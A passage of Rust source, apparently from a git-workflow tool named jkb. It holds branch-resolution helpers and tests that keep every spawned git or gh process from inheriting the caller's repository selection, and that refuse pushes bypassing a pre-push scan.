/// a local branch is deleted post-merge or on a fresh clone, was reported "gone, remove the stale
/// tag" while it still carried unmerged work.
///
/// It is deliberately **not** the answer to "is this string a branch". Its argument is assumed to
/// be one already, and its probe is `rev-parse`, which resolves a tag, a raw object id and
/// `origin/<b>` alike — so used as an admission check it accepts values that are not branches at
/// all. That question is [`branch_name`], and the difference between the two is what let an
/// `origin/`-qualified land target be stored under a key `staging ls` could never look up.
///
/// # Errors
/// Returns an error if `git` cannot be executed.
pub fn branch_ref(dir: &Path, branch: &str, prefer: Prefer) -> Result<Option<String>> {
    valid_ref(branch)?;
    let candidates = match prefer {
        Prefer::Remote => [format!("origin/{branch}"), branch.to_owned()],
        Prefer::Local => [branch.to_owned(), format!("origin/{branch}")],
    };
    for candidate in &candidates {
        if exists(dir, candidate)? {
            return Ok(Some(candidate.clone()));
        }
    }
    Ok(None)
}

/// Make sure `branch` exists locally, **preferring an existing remote-tracking copy** over
/// `start`.
///
/// The distinction from [`create_branch`] is the whole point, and it is per-caller rather than
/// universal:
///
/// - *Adopt the remote* when the branch is one the caller is **referring to** — an explicit
///   `--onto <batch>`, or a session branch whose commits may already have been pushed. Cutting a
///   namesake from `start` there produces a branch carrying none of the work the name means, which
///   git accepts silently because no local ref exists, and the eventual push is rejected as
///   non-fast-forward.
/// - Use [`create_branch`] when the caller is **making a new branch** and `start` is the point it
///   must begin at. Adopting a same-named remote branch there is the opposite failure: a "fresh"
///   batch named after a task silently becomes some earlier, possibly already-merged batch.
///
/// This lived inside `create_branch` for one commit, which made that function ignore its own
/// `start` argument — a primitive whose name and signature promise something it does not do is a
/// trap for whoever calls it next.
///
/// # Errors
/// Returns an error if `git` cannot be executed or refuses to create the branch.
/// Returns whether the branch was **created here** rather than already existing.
///
/// Used only by [`worktree_add`], to undo a branch it created when the worktree add then fails.
/// It was once threaded out to the cut-point writer as evidence that a record under this name
/// belonged to a different branch — a flag every caller had to supply, and one a crash between
/// the git write and the database write loses. There is no cut point to protect any more.
pub fn ensure_branch(dir: &Path, branch: &str, start: &str) -> Result<bool> {
    // Composed from [`adopt_remote`] rather than repeating its logic: two functions that both
    // knew how to prefer a remote copy is the overlap that once made `create_branch` silently
    // ignore its own `start` argument.
    if adopt_remote(dir, branch)? {
        return Ok(false);
    }
    create_branch(dir, branch, start)
}

/// Create the local `branch` from its remote-tracking copy when that is the only place it
/// exists. Returns whether the branch is usable locally afterwards.
///
/// Separate from [`ensure_branch`] because it needs **no start point**: it either adopts what is
/// already published or reports that there is nothing to adopt. That matters at the callers that
/// resolve a land target, where computing a start point means resolving trunk — which fails in a
/// repo whose trunk cannot be discovered, and which is not needed at all when the branch exists.
///
/// # Errors
/// Returns an error if `git` cannot be executed or refuses to create the branch.
pub fn adopt_remote(dir: &Path, branch: &str) -> Result<bool> {
    valid_ref(branch)?;
    if has_branch(dir, branch)?.is_yes() {
        return Ok(true);
    }
    let Some(remote) = branch_ref(dir, branch, Prefer::Remote)? else {
        return Ok(false);
    };
    git_must(dir, &["branch", branch, &remote])?;
    Ok(true)
}

#[cfg(test)]
mod tests {
    use super::{current_branch, default_trunk, deletions_only, git_cmd, is_dirty, key, trunk};
    use jkb_fsm::Fact;
    use std::path::Path;
    use std::process::Command;

    /// Bubblewrap masks a denied file with `/dev/null`, so the pin's walk tells a mask by that
    /// device number: `/dev/null` itself is a real 1:3 character device to test against (no mknod
    /// needed), and `/dev/zero` (1:5) is a device that masks nothing. A file and a directory are not
    /// devices at all.
    #[test]
    fn a_sandbox_mask_is_dev_null_s_device_and_nothing_else() {
        let meta = |p: &str| std::fs::symlink_metadata(p).unwrap();
        assert!(super::is_sandbox_mask(&meta("/dev/null")));
        assert!(!super::is_sandbox_mask(&meta("/dev/zero")));
        assert!(!super::is_sandbox_mask(&meta("/")));
        let f = tempfile::NamedTempFile::new().unwrap();
        assert!(!super::is_sandbox_mask(
            &std::fs::symlink_metadata(f.path()).unwrap()
        ));
        let masked = super::SandboxMasked::at(Path::new("/r/x"));
        assert!(masked
            .to_string()
            .starts_with("/r/x is masked by your sandbox"));
        let source = std::error::Error::source(&masked).unwrap();
        assert!(source.is::<super::NotPinnable>(), "{source}");
    }

    /// jkb's own hooks-off git cannot push. The pre-push hook is the personal-identifier scan's trust
    /// boundary, and every jkb git call runs with `core.hooksPath=/dev/null`: a push through it would
    /// publish unscanned. Adding `push` to `SAFE_SUBCOMMANDS` means running `jkb scrub pre-push`'s
    /// scan on that path first, as a deliberate, reviewed edit.
    #[test]
    fn jkb_s_git_cannot_push_so_no_push_skips_the_pre_push_scan() {
        for args in [
            &["push"][..],
            &["push", "origin", "main"],
            &["-c", "core.hooksPath=/dev/null", "push", "--no-verify"],
            &["send-pack", "origin"],
        ] {
            let e = super::allowed(args).expect_err("a push must be refused");
            assert!(e.to_string().contains("does not run `git"), "{args:?}: {e}");
        }
        assert!(super::allowed(&["ls-remote"]).is_ok());
    }

    /// Configuration injection is deliberately NOT stripped: the dev container carries
    /// `safe.directory` grants in `GIT_CONFIG_PARAMETERS`, and removing those makes git refuse
    /// the checkout. Pinned so the list is not "tidied" into a blanket sweep.
    #[test]
    fn config_injection_is_left_alone() {
        let cmd = git_cmd(Path::new("/somewhere"), &["status"]);
        let removed: Vec<String> = cmd
            .get_envs()
            .filter(|(_, v)| v.is_none())
            .map(|(k, _)| k.to_string_lossy().into_owned())
            .collect();
        for keep in ["GIT_CONFIG_COUNT", "GIT_CONFIG_PARAMETERS"] {
            assert!(
                !removed.iter().any(|k| k == keep),
                "{keep} must not be stripped — it carries safe.directory grants"
            );
        }
    }

    /// How a process gets BUILT here — every spelling, because the guard is about the
    /// spawn and not about one way of writing it. Keyed on `Command::new(` alone, the
    /// three `Command::cargo_bin("jkb")` fixtures were invisible: deleting the
    /// `isolate_git_env` line from `Fixture::jkb` left this guard and the whole suite
    /// green, while the doc above claimed NO SPAWN IN THE CRATE goes unscrubbed. Measured.
    const SPAWN_FORMS: &[&str] = &["Command::new(", "cargo_bin("];

    /// `(file, fn)` — each of these is separately asserted to scrub, by the test named.
    const SCRUBBERS: &[(&str, &str)] = &[
        ("src/gitrepo.rs", "git_in"), // every_git_call_drops_the_callers_repository_selection
        ("src/gitrepo.rs", "fixture_git"), // the_test_fixtures_do_not_reach_another_repository
        ("src/pr.rs", "gh_cmd"),      // the_gh_spawn_does_not_inherit_a_repository_selection
        ("src/ci_poll.rs", "gh_cmd"), // gh_is_run_by_absolute_path_with_its_selection_removed
        ("src/session.rs", "gate_cmd"), // the_gate_spawn_does_not_inherit_a_repository_selection
        ("src/check_cli.rs", "check_command"), // the_check_spawn_does_not_inherit_a_repository_selection
        ("src/archive.rs", "fixture_git"), // the_archive_fixture_does_not_reach_another_repository
        ("src/git_audit.rs", "fixture_git"), // the_audit_fixture_does_not_reach_another_repository
        ("src/exec_cli/tests.rs", "fixture_git"), // the_exec_fixture_does_not_reach_another_repository
        ("src/scrub.rs", "scanner_cmd"), // the_scanner_spawn_does_not_inherit_a_repository_selection
        ("src/scrub/tests.rs", "fixture_git"), // the_scrub_fixture_does_not_reach_another_repository
        // The spawn is in `git_cmd`, which delegates to `isolate_git_env`; the KEY is where
        // the spawn is, since that is what the scan can see.
        ("tests/sessions.rs", "git_cmd"), // the_fixture_isolation_covers_selection_and_config
        ("tests/sessions.rs", "jkb"),     // the_session_fixture_jkb_does_not_inherit_a_repository
        ("tests/cli.rs", "jkb_bare"),     // the_cli_fixture_does_not_inherit_a_repository
        ("tests/onboard.rs", "jkb_bare"), // the_onboard_fixtures_do_not_inherit_a_repository
        ("tests/onboard.rs", "git_cmd"),  // the_onboard_fixtures_do_not_inherit_a_repository
        ("tests/agent_worktrees.rs", "jkb"), // the_agent_worktree_fixtures_do_not_inherit_a_repository
        ("tests/agent_worktrees.rs", "git_cmd"), // the_agent_worktree_fixtures_do_not_inherit_a_repository
    ];
    /// `(file, fn)` — spawns that do NOT resolve a repository, listed so that adding one
    /// is a decision rather than an omission.
    const NOT_REPO_AWARE: &[(&str, &str, &str)] = &[
        (
            "src/trace_cli.rs",
            "free_gb",
            "spawns `df` on a fixed path to read its free space; it is never asked about a \
             repository",
        ),
        (
            "src/owner.rs",
            "a_reaped_child_is_established_dead",
            "spawns a shell purely to own a pid; it is never asked about a repository",
        ),
        (
            "src/archive.rs",
            "the_old_store_s_files_are_never_opened",
            "spawns `mkfifo` on a temp path; it is never asked about a repository",
        ),
        (
            "src/session.rs",
            "gate_place",
            "asks `docker inspect` whether the dev container is running; it is never asked about a \
             repository (the gate itself runs through `gate_cmd`)",
        ),
        (
            "src/transcripts.rs",
            "sweep_dev_container",
            "spawns `docker`, which is addressed by CONTAINER NAME and never resolves a \
             repository: the thing it acts on is a named volume inside that container, and \
             the caller's cwd changes nothing about which container is poked",
        ),
        (
            "tests/cli.rs",
            "serve_under_nohup_keeps_sighup_ignored",
            "spawns `nohup` to start `jkb serve` with SIGHUP ignored; nohup resolves no \
             repository, and the jkb it execs gets the program, arguments and every environment \
             setting and removal of a `jkb()`-built command, so `jkb_bare`'s scrub reaches it",
        ),
        (
            "tests/cli.rs",
            "start",
            "`FakeClaude::start` spawns `/bin/sh`, under the name `claude`, to run `jkb notify hook` \
             as Claude Code does; the shell resolves no repository, and the jkb it runs gets the \
             program and every environment setting and removal of a `jkb_bare()`-built command, \
             so `jkb_bare`'s scrub reaches it",
        ),
        (
            "src/rbac_cli.rs",
            "bash_run",
            "spawns `bash` to word-split literal command strings, with `jkb` shadowed by a shell \
             function; it calls `env_clear`, so it inherits no `GIT_*` variable to be scrubbed \
             of, and its `PATH` is empty -- or, for the hidden-jkb oracle, a fake `jkb` plus \
             `/usr/bin:/bin` -- so no row reaches a repository-resolving tool",
        ),
        (
            "src/test_bash.rs",
            "resolve_bash",
            "spawns each candidate `bash` only to print `BASH_VERSINFO`; it calls `env_clear` and \
             runs no command, so it is never asked about a repository",
        ),
        (
            "src/worktree_ops.rs",
            "git_calls",
            "spawns `bash` on the hook's literal table rows to see which `git` calls it makes; it \
             calls `env_clear`, so it inherits no `GIT_*` variable to be scrubbed of, and its `PATH` \
             holds only a fake `git` that logs its arguments, fake `cat`/`tee`/`jkb`, and links to \
             `bash`, `sh` and the wrapper programs -- so no row reaches a real git or repository",
        ),
        (
            "jkb-land-trust/src/jail.rs",
            "command",
            "`JailSpec::command` spawns `bwrap` for a landing's jail or, for the end-to-end tests, the \
             same program through `/usr/bin/env -i`; both call `env_clear`, and the program inside \
             runs under `env -i` with an allowlisted environment, so it inherits no `GIT_*` variable \
             to be scrubbed of — git inside resolves the repository by `-C` or its working \
             directory, a path the jail binds",
        ),
        (
            "jkb-land-trust/src/git/tests.rs",
            "git",
            "the trust base's test fixture: it calls `env_clear` and keeps only PATH, so it inherits no \
             `GIT_*` variable, and names its repository by `-C`",
        ),
        (
            "jkb-land-trust/src/trust/tests.rs",
            "wt_git",
            "the trust base's worktree fixture: it calls `env_clear` and keeps only PATH, so it \
             inherits no `GIT_*` variable, and names its repository by `-C`",
        ),
        (
            "jkb-land-trust/src/git.rs",
            "host_git",
            "the land gate's git on its own area (`objects.git`, `work/`): it calls `env_clear` and \
             builds the environment from an allowlist, so it inherits no `GIT_*` variable, and names \
             its repository by `-C`",
        ),
        (
            "jkb-land/tests/boundary.rs",
            "the_installed_binary_builds_neither_crate_with_testing",
            "runs `cargo tree --offline` over the workspace's manifests to read the installed \
             binary's feature graph; it runs no git and is never asked about a repository",
        ),
        (
            "jkb-land-trust/src/jail.rs",
            "gate_command",
            "starts `sudo -n -u jkb-land <pinned jkb> exec land-gate`; it calls `env_clear` and sets \
             only `PATH`, so nothing of the runner's environment reaches the gate, which runs git \
             only through `host_git` and its jails",
        ),
        (
            "jkb-land-trust/src/jail.rs",
            "firewall_command",
            "starts `sudo -n /usr/local/bin/init-firewall.sh`, the egress firewall raise; it calls \
             `env_clear` and sets only `PATH`, and the script runs iptables and ipset, never git",
        ),
        (
            "jkb-land-trust/src/jail.rs",
            "test_command",
            "the `testing` feature's stand-in for `firewall_command`: it calls `env_clear` and sets \
             only `PATH`, and the land runner's tests run a shell script in it that runs no git",
        ),
        (
            "src/exec_cli/land_runner/tests.rs",
            "a_stub_git_first_on_the_inherited_path_never_runs",
            "spawns this test binary itself, to run one test in a child whose PATH it sets; the \
             child's git calls go through `git_in`, which scrubs the repository selection",
        ),
        (
            "src/exec_cli/land_runner/tests.rs",
            "every_entry_installs_the_lookup_and_a_second_cannot_replace_it",
            "spawns this test binary itself, to run one land-runner entry in a process of its own              (each installs a process-wide lookup); the entries it runs move nothing and ask no              repository anything",
        ),
        (
            "src/exec_cli/land_runner/tests.rs",
            "a_land_area_made_under_umask_002_is_trusted",
            "spawns this test binary itself through `/bin/sh -c 'umask 002 && exec …'`, to run one \
             landing under the land uid's umask (process-wide, so not in this process); the child's \
             git calls go through `fixture_git` and the runner's own, both scrubbed",
        ),
        (
            "jkb-land-trust/src/git/tests.rs",
            "host_git_creates_under_umask_002",
            "spawns this test binary itself through `/bin/sh -c 'umask 002 && exec …'`, to run one \
             test under the land uid's umask (process-wide, so not in this process); the child's git \
             calls go through the fixture `git` and `host_git`, both `env_clear`ed and `-C`-named",
        ),
        (
            "jkb-land-trust/src/jail/tests.rs",
            "ui_check",
            "runs the ui probe's fixed script under a shell over stub `Xvfb` and Electron programs, \
             its environment cleared; the script runs no git",
        ),
        (
            "jkb-land-trust/src/jail/tests.rs",
            "a_display_that_does_not_come_up_is_reported_with_the_tail_of_xvfb_s_stderr",
            "runs the ui probe's fixed script under a shell with a PATH holding no Xvfb, its \
             environment cleared; the script runs no git",
        ),
        (
            "src/exec_cli/forward/tests.rs",
            "the_lock_is_released_while_another_thread_spawns",
            "spawns `true` in a loop only so that some child is always between its fork and its \
             exec; it is never asked about a repository",
        ),
    ];

    /// The function a declaration line declares, or `UNPARSED` when the line declares one
    /// in a shape this scan does not model. `None` when it is not a declaration at all.
    ///
    /// Qualifiers are enumerated rather than guessed at, and anything else before `fn`
    /// makes the answer `UNPARSED` — the honest third value.
    const UNPARSED: &str = "<unparsed declaration>";
    fn declared_fn(trimmed: &str) -> Option<&str> {
        // `fn` must be a whole token: `fn foo`, never `fn(u8) -> u8` (a fn-pointer type).
        let at = trimmed
            .match_indices("fn ")
            .find(|(i, _)| *i == 0 || trimmed.as_bytes()[i - 1] == b' ')?;
        let before = &trimmed[..at.0];
        let known = before.split_whitespace().all(|tok| {
            matches!(
                tok,
                "pub" | "const" | "async" | "unsafe" | "extern" | "default"
            ) || tok.starts_with("pub(")
                || (tok.starts_with('"') && tok.ends_with('"'))
        });
        if !known {
            return Some(UNPARSED);
        }
        let rest = &trimmed[at.0 + 3..];
        let name = rest.split(['(', '<']).next().unwrap_or(rest).trim();
        if name.is_empty() {
            Some(UNPARSED)
        } else {
            Some(name)
        }
    }

    /// EVERY EXEMPTION NAMES A TEST, AND THAT TEST EXISTS — lifted out of the guard above so
    /// the guard stays readable and this stays one question. `src/archive.rs` was exempted on
    /// a trailing comment naming `the_archive_fixture_does_not_reach_another_repository`,
    /// which existed nowhere in the crate — so that fixture was exempt by location with
    /// nothing observing it, and deleting its scrub left the whole suite green. That is the
    /// "a claimed pin that does not exist is worse than no claim" defect, granted BY the
    /// allowlist whose doc asserts each entry is separately checked. So the comment is the
    /// machine-checked part now and cannot rot into a false claim.
    fn every_exemption_names_a_test_that_observes_it(
        root: &Path,
        files: &[std::path::PathBuf],
        scrubbers: &[(&str, &str)],
    ) {
        let all_src: String = files
            .iter()
            .filter_map(|f| std::fs::read_to_string(f).ok())
            .collect();
        let code_src = super::code_only(&all_src);
        // Assembled, never written whole: see the anchor below.
        let marker = ["const ", "SCRUBBERS"].concat();
        let mut unpinned: Vec<String> = Vec::new();
        let mut parsed: Vec<(String, String)> = Vec::new();
        let mut in_list = false;
        let self_src = std::fs::read_to_string(root.join("src/gitrepo.rs")).expect("read self");
        for line in self_src.lines() {
            // THE DECLARATION, and the needle is ASSEMBLED AT RUN TIME so that this line
            // cannot be it.
            //
            // WHEN THE CONST LIVED INSIDE THIS TEST, BELOW the scan, a literal
            // `line.contains("const SCRUBBERS")` matched its OWN source first — it reached the
            // right entries only because nothing in between happened to trim to `];` or start
            // with `(`, and one `vec![…];` in this function ended the scan on the wrong list.
            // Adding `&& line.contains("= &[")` did NOT fix it: that predicate is also true of
            // the line spelling it. Measured, both ways.
            //
            // The const has since moved to module scope ABOVE the scan, so a literal needle
            // would find the const first today and the bug would not reproduce. That is a fact
            // about the current layout, not a property of the scan: moving either block back
            // restores it. The assembled marker is what makes the anchor about the LIST rather
            // than about where this scanner happens to sit, and the identity assertion below is
            // what would notice if it stopped being.
            if line.contains(&marker) && line.contains("= &[") {
                in_list = true;
                continue;
            }
            if !in_list {
                continue;
            }
            if line.trim() == "];" {
                break;
            }
            // An ENTRY line, whatever it carries — counted before the comment is looked for, so
            // that an entry written without one is a failure rather than a silent skip. Written
            // the other way round (find the comment, then check the entry), a comment-less entry
            // `continue`d and its exemption was granted with no named test at all: the archive.rs
            // defect this check exists to close, one shape over.
            if !line.trim_start().starts_with('(') {
                continue;
            }
            // The (file, fn) pair this line declares, so the premise below can be about
            // IDENTITY rather than arity — a count matches for any six lines at all.
            let pair = line
                .trim()
                .trim_start_matches('(')
                .split_once(')')
                .map_or("", |(inner, _)| inner);
            let mut halves = pair
                .split(',')
                .map(|h| h.trim().trim_matches('"').to_owned());
            parsed.push((
                halves.next().unwrap_or_default(),
                halves.next().unwrap_or_default(),
            ));
            let Some((_, named)) = line.split_once("// ") else {
                unpinned.push(format!("{} names no test at all", line.trim()));
                continue;
            };
            let named = named.trim();
            // CODE, not text — the same rule the spawn scan above had to learn, and it matters
            // more here: these tests carry long comment blocks that name the very constructor
            // they are vouching for, so a prose scan would accept a test that only TALKS about
            // it. `code_only` blanks in place, so indices into it are indices into `all_src`.
            let Some(at) = code_src.find(&format!("fn {named}(")) else {
                unpinned.push(format!(
                    "{} names `{named}`, which is not a function here",
                    line.trim()
                ));
                continue;
            };
            // ...and the named test must OBSERVE the constructor it is named beside. Existing
            // somewhere in the crate is not evidence about this entry — a test could be named
            // here and assert something else entirely, which is the same "reads as pinned and
            // is not" shape one level up.
            //
            // The body ends at the first closing brace AT THE FUNCTION'S OWN INDENTATION, which
            // is DERIVED rather than assumed. `\n    }` was hard-coded, on the assumption that
            // every test here sits inside `mod tests`; `tests/sessions.rs` holds its tests at
            // top level, so the pattern matched the first brace NESTED inside the function
            // instead. Measured on `the_fixture_isolation_covers_selection_and_config`: the
            // body stopped at its inner `for … { … }`, six characters short of the real end.
            // Harmless there only because the constructor is called on the line above it — a
            // constructor used after that block would have been reported missing when it is
            // not, and the `map_or(body, …)` fallback fails the other way, handing `contains`
            // the rest of the crate so that it is true of almost anything. So both are gone:
            // the indentation is read off the declaration, and a body with no end is a failure.
            let line_start = code_src[..at].rfind('\n').map_or(0, |i| i + 1);
            let indent: String = code_src[line_start..at]
                .chars()
                .take_while(|c| c.is_whitespace())
                .collect();
            let Some(end) = code_src[at..].find(&format!("\n{indent}}}")) else {
                unpinned.push(format!(
                    "{} names `{named}`, whose body has no end at its own indentation",
                    line.trim()
                ));
                continue;
            };
            let body = &code_src[at..at + end];
            // An entry whose constructor cannot be read is a failure too. `map_or("", …)` plus
            // an `is_empty` skip granted the exemption with nothing checked — the same silent
            // skip the comment-less entry above had to be turned into a failure.
            let Some(ctor) = line
                .split_once(", \"")
                .and_then(|(_, r)| r.split_once('"'))
                .map(|(n, _)| n)
                .filter(|n| !n.is_empty())
            else {
                unpinned.push(format!(
                    "{} names no constructor we could read",
                    line.trim()
                ));
                continue;
            };
            if !body.contains(ctor) {
                unpinned.push(format!(
                    "{} names `{named}`, which never mentions `{ctor}` in code",
                    line.trim()
                ));
            }
        }
        // The premise, and it is about IDENTITY. `scrubbers.len() >= 6` was `6 >= 6` on a const
        // array of six, so it could not fail whatever the parse did; counting what was parsed
        // instead fixed the arity but still said nothing about WHICH six lines were read — any
        // six would have satisfied it, including six from a different list that happened to sit
        // where the scan landed. The pairs the scan reads must BE the pairs the compiler saw.
        let declared: Vec<(String, String)> = scrubbers
            .iter()
            .map(|(f, c)| ((*f).to_owned(), (*c).to_owned()))
            .collect();
        assert_eq!(
            parsed, declared,
            "the SCRUBBERS parse did not read the list the compiler saw; the block moved, was \
             renamed or was reformatted, so the entries checked were not its entries"
        );
        assert!(
            unpinned.is_empty(),
            "a SCRUBBERS entry grants an exemption while naming no test, a test that does not \
             exist, or one that never mentions the constructor it exempts: {unpinned:?}"
        );
    }

    /// The roots the spawn scan walks, each with the prefix its files are named under: this crate,
    /// named from its root, and the land runner's two (`jkb-land`, `jkb-land-trust`), whose spawns
    /// the binary runs as its own, named from the crates directory (`jkb-land-trust/src/jail.rs`).
    fn spawn_scan_roots() -> [(&'static str, std::path::PathBuf); 3] {
        [
            ("", crate::repo_file("crates/jkb-cli")),
            ("jkb-land", crate::repo_file("crates/jkb-land")),
            ("jkb-land-trust", crate::repo_file("crates/jkb-land-trust")),
        ]
    }

    /// NO SPAWN IN THE CRATE — production or test — resolves a repository from
    /// the environment without going through a scrubbing constructor.
    ///
    /// It began as a check that every git spawn in THIS MODULE is built by `git_cmd` — added
    /// because the behavioural test observes `git_cmd` only, so reverting `git()` to a bare
    /// `Command::new("git")` left the suite green while the doc claimed otherwise. That check
    /// is now a special case of this one and has been retired; its distinctive premise (this
    /// file holds exactly one production git spawn, so an empty result is not a broken walk)
    /// is asserted below.
    ///
    /// The rules it had to learn, each from a defect it had missed:
    ///
    /// 1. **Test code counts.** The first version cut every file at its `mod tests`, so it could
    ///    not see that this module's OWN four fixtures scrubbed nothing. Measured: with
    ///    `GIT_DIR`/`GIT_WORK_TREE` exported and a dirty checkout at the other end, running
    ///    `gitrepo::tests` commits into that repository, creates branches `deep/er` and
    ///    `mergecommit` in it, and moves its HEAD. A guard that exempts the half where the
    ///    damage was is not a guard.
    /// 2. **Exempt by LOCATION, not by name.** Keyed on the bare name `git_cmd`, a new module
    ///    copying the idiom — name included, which is the likeliest way a fifth spawn gets
    ///    written, since two files already spell it that way — was exempt on arrival.
    /// 3. **Every spawn is classified.** A program that does not resolve a repository is listed
    ///    too, with its reason, so adding one forces the decision either way rather than
    ///    defaulting to silence.
    #[test]
    fn no_spawn_in_the_crate_resolves_a_repository_unscrubbed() {
        let roots = spawn_scan_roots();
        let root = &roots[0].1;
        let mut files: Vec<std::path::PathBuf> = Vec::new();
        // The CRATE ROOT, so the claim "every .rs under the crate" is true — a `build.rs` git
        // spawn was outside a `src/` + `tests/` walk while the doc said coverage was complete.
        // `target/` is skipped: it holds generated sources that are not ours to classify.
        let mut stack: Vec<std::path::PathBuf> = roots.iter().map(|(_, d)| d.clone()).collect();
        while let Some(dir) = stack.pop() {
            let Ok(entries) = std::fs::read_dir(&dir) else {
                continue;
            };
            for e in entries.flatten() {
                let path = e.path();
                if path.is_dir() {
                    if path.file_name().is_some_and(|n| n == "target") {
                        continue;
                    }
                    stack.push(path);
                } else if path.extension().is_some_and(|x| x == "rs") {
                    files.push(path);
                }
            }
        }
        // Finding no files means the walk is broken, and an empty result would read exactly
        // like a clean sweep — the `check_shell_syntax` lesson.
        assert!(
            files.len() >= 5,
            "walked {} source files under {}; the walk is broken, not the code",
            files.len(),
            root.display()
        );

        let mut stray: Vec<String> = Vec::new();
        let mut exempted: std::collections::HashSet<(&str, &str)> =
            std::collections::HashSet::new();
        let mut found = 0usize;
        for path in &files {
            let Ok(src) = std::fs::read_to_string(path) else {
                continue;
            };
            let rel = roots
                .iter()
                .find_map(|(name, dir)| Some(Path::new(name).join(path.strip_prefix(dir).ok()?)))
                .unwrap_or_else(|| path.clone())
                .display()
                .to_string();
            // CODE, not text. A raw-line scan cannot see a call rustfmt has split across lines
            // (measured: that form evaded this guard, while a block comment and a closure did
            // not), and it needed two special cases — skip `//` lines, skip lines carrying an
            // escaped quote — that existed only to stop the guard's own source matching itself.
            // Blanking comments and literals removes the blind spot and both special cases.
            let scanned = super::code_only(&src);
            let mut enclosing = "<no enclosing fn>";
            for (i, line) in scanned.lines().enumerate() {
                let trimmed = line.trim_start();
                // AN UNRECOGNIZED DECLARATION IS NOT THE PREVIOUS FUNCTION. A three-prefix list
                // (`pub fn`/`pub(crate) fn`/`fn`) did not match `pub(super) fn`, so `enclosing`
                // kept the name above it — and an unscrubbed `gh` spawn written immediately
                // after `gh_cmd` inherited `gh_cmd`'s exemption and passed. Measured. That is
                // exempt-on-arrival reproduced inside the mechanism that exists to stop it, and
                // it is this project's central rule broken in its own enforcement: an unknown
                // must never be spelled as a definite answer.
                //
                // So a line is classified in three ways, not two: not a declaration (carry on),
                // a declaration whose name we parsed, or a declaration in a shape we do not
                // model — which becomes a sentinel no allowlist entry can equal, so the spawn
                // below it is REPORTED rather than exempted. Adding a spelling is then a
                // failing test, never a silent hole.
                if let Some(name) = declared_fn(trimmed) {
                    enclosing = name;
                }
                if !SPAWN_FORMS.iter().any(|f| line.contains(f)) {
                    continue;
                }
                found += 1;
                let here = (rel.as_str(), enclosing);
                if SCRUBBERS.iter().any(|&(f, n)| f == here.0 && n == here.1) {
                    continue;
                }
                if let Some(&(f, n, why)) = NOT_REPO_AWARE
                    .iter()
                    .find(|&&(f, n, _)| f == here.0 && n == here.1)
                {
                    let _ = why;
                    exempted.insert((f, n));
                    continue;
                }
                stray.push(format!("{rel}:{} in `{enclosing}`", i + 1));
            }
        }
        assert!(
            found >= 6,
            "found {found} spawns; the scan is broken, not the code"
        );
        // An exemption that matched no spawn is not harmless: it pre-approves whatever spawn is
        // next written under that (file, fn) name. One outlived its test's deletion this way, with
        // the scan green (stage-5 review).
        let stale: Vec<_> = NOT_REPO_AWARE
            .iter()
            .filter(|&&(f, n, _)| !exempted.contains(&(f, n)))
            .collect();
        assert!(
            stale.is_empty(),
            "NOT_REPO_AWARE names spawns that no longer exist; remove them: {stale:?}"
        );

        every_exemption_names_a_test_that_observes_it(root, &files, SCRUBBERS);

        let self_src = std::fs::read_to_string(root.join("src/gitrepo.rs")).expect("read self");

        // The retired per-module check's distinctive premise: this file holds exactly ONE
        // production git spawn, in `git_in`. It is what makes an empty `stray` above mean
        // "nothing bypasses" rather than "the slice was wrong" for the file that matters most.
        let self_prod = match self_src.find("\n#[cfg(test)]\nmod tests {") {
            Some(cut) => &self_src[..cut],
            None => panic!("this module has a `mod tests`, which marks the end of production code"),
        };
        assert_eq!(
            SPAWN_FORMS
                .iter()
                .map(|f| super::code_only(self_prod).matches(f).count())
                .sum::<usize>(),
            1,
            "expected exactly one production git spawn in gitrepo.rs (in `git_in`); the scan is \
             looking at the wrong slice or the spawn has been respelled"
        );
        assert!(
            stray.is_empty(),
            "a tool is spawned outside any scrubbing constructor, so it inherits the caller's \
             repository selection and may act on an unrelated repository. Route it through one \
             of {SCRUBBERS:?}, or list it in NOT_REPO_AWARE with the reason: {stray:?}"
        );
    }

    /// Everything production SELECTS is also dropped by the fixtures.
    ///
    /// The two were coupled by construction until round 26: both `fixture_git` builders called
    /// `scrub_repo_selection` on top of the config isolation, so a name added to
    /// `REPO_SELECTION_VARS` reached the fixtures automatically. That call was removed because it
    /// had become redundant AND was pinning nothing — but removing it also removed the coupling,
    /// and nothing replaced it: measured in round 27, adding `"GIT_OBJECT_DIRECTORY"` to
    /// `REPO_SELECTION_VARS` and `EXPECT_SELECTION_REMOVED` left 118 tests passing while the two
    /// library fixtures no longer dropped it, and with that variable exported they wrote loose
    /// objects into a foreign object store.
    ///
    /// This is containment, not parity. `MUST_DROP` is deliberately WIDER by three names, for two
    /// different reasons: the `GIT_CONFIG_*` channels, because production must not discard the
    /// `safe.directory` grants this container carries there; and `GIT_TEMPLATE_DIR`, because
    /// production never runs `git init`. So the assertion is one-directional and production may
    /// grow without the fixture list being wrong. It reads the constants the compiler saw, not
    /// their source text, which is what the deleted parity test did wrong.
    #[test]
    fn the_fixtures_drop_everything_production_selects() {
        let missing: Vec<&str> = super::REPO_SELECTION_VARS
            .iter()
            .filter(|v| !super::fixture_env::MUST_DROP.contains(v))
            .copied()
            .collect();
        assert!(
            missing.is_empty(),
            "production selects {missing:?} but the test fixtures do not drop them, so every \
             fixture `git` would inherit them from the developer's shell. Add each to \
             `MUST_DROP` and to `EXPECT_DROPPED` in tests/common/mod.rs — that is the edit, and \
             it is not the same as editing `REPO_SELECTION_VARS` back down."
        );
    }

    /// Every git spawn in this module drops the caller's repository selection.
    ///
    /// Asserted on the built `Command` rather than by exporting the variables, because
    /// `std::env::set_var` is process-global and would race every other test in this binary —
    /// the assertion would then be flaky in exactly the direction that reads as a pass.
    /// That git honours these over `-C` is git's own documented precedence, measured for the
    /// shell half in `scripts/tests/git-hooks.test.sh::case6p`; what can drift here, and what
    /// this pins, is whether jkb still asks it to.
    #[test]
    fn every_git_call_drops_the_callers_repository_selection() {
        super::assert_scrubbed(
            "git",
            &git_cmd(Path::new("/somewhere"), &["rev-parse", "--show-toplevel"]),
            &[],
        );
        // The config audit reads through the same spawn.
        super::assert_scrubbed(
            "git",
            &super::git_in(Path::new("/somewhere"), &["config", "--list"]),
            &[],
        );
    }

    /// The ONE builder for every git spawn in this test module.
    ///
    /// The fixtures used to neutralize the developer's git CONFIG and not the three variables
    /// that SELECT a repository — and those outrank `-C`. Measured on this branch: with
    /// `GIT_DIR`/`GIT_WORK_TREE` exported (the bare-dotfiles shell recipe), running these tests
    /// commits into the developer's unrelated repository, creates branches `deep/er` and
    /// `mergecommit` in it, and moves its HEAD off `main`. That is `./scripts/check.sh` — the
    /// gate `jkb task land` and the merge queue trust — writing to somebody else's repo.
    ///
    /// The identical incident had already been fixed in `tests/sessions.rs` and `archive.rs`
